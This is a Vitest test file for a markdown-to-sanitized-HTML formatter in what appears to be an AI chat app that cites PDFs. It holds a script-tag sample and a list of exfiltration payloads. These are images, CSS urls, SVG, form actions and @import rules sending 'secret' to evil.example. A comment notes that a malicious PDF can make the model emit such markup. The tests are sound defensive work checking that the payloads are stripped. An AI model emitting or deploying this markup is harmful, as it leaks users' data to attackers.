import { describe, it, expect } from 'vitest'
import { formatMessage } from '@/lib/format'

describe('formatMessage', () => {
	it('renders markdown to sanitized HTML', () => {
		const html = formatMessage('**bold** *em*')
		expect(html).toContain('<strong>bold</strong>')
		expect(html).toContain('<em>em</em>')
	})

	it('strips script tags via DOMPurify', () => {
		const html = formatMessage('hi <script>alert(1)</script>')
		expect(html).not.toContain('<script>')
		expect(html).toContain('hi')
	})

	it('handles empty / nullish input', () => {
		expect(formatMessage('')).toBe('')
		expect(formatMessage(null)).toBe('')
		expect(formatMessage(undefined)).toBe('')
	})

	// A malicious PDF can make the model emit markup that calls another server.
	it.each([
		'![x](https://evil.example/?q=secret)',
		'<img src="https://evil.example/?q=secret">',
		'<div style="background:url(https://evil.example/?q=secret)">x</div>',
		'<table background="https://evil.example/?q=secret"><tr><td>x</td></tr></table>',
		'<svg><image href="https://evil.example/?q=secret"/></svg>',
		'<video src="https://evil.example/v" poster="https://evil.example/p"></video>',
		'<input type="image" src="https://evil.example/?q=secret">',
		'<form action="https://evil.example/"><button>Sign in</button></form>',
		'<style>@import "https://evil.example/a.css";</style>',
	])('removes markup that contacts a remote server: %s', (input) => {
		expect(formatMessage(input)).not.toContain('evil.example')
	})

	it('keeps links, tables, task lists and citation chips', () => {
		expect(formatMessage('[a](https://example.com)')).toContain('href="https://example.com"')
		expect(formatMessage('|a|b|\n|:-:|-|\n|1|2|')).toContain('<th align="center">a</th>')
		expect(formatMessage('|a|\n|-|\n|1|')).toContain('md-table-scroll')
		expect(formatMessage('- [x] done')).toContain('type="checkbox"')
		expect(formatMessage('3. c')).toContain('start="3"')
		const chip = formatMessage(
			'<button class="citation-chip" data-doc-id="1" data-page="2" title="a.pdf">a.pdf</button>',
		)
		for (const part of ['class="citation-chip"', 'data-doc-id="1"', 'data-page="2"', 'title="a.pdf"']) {
			expect(chip).toContain(part)
		}
	})
})
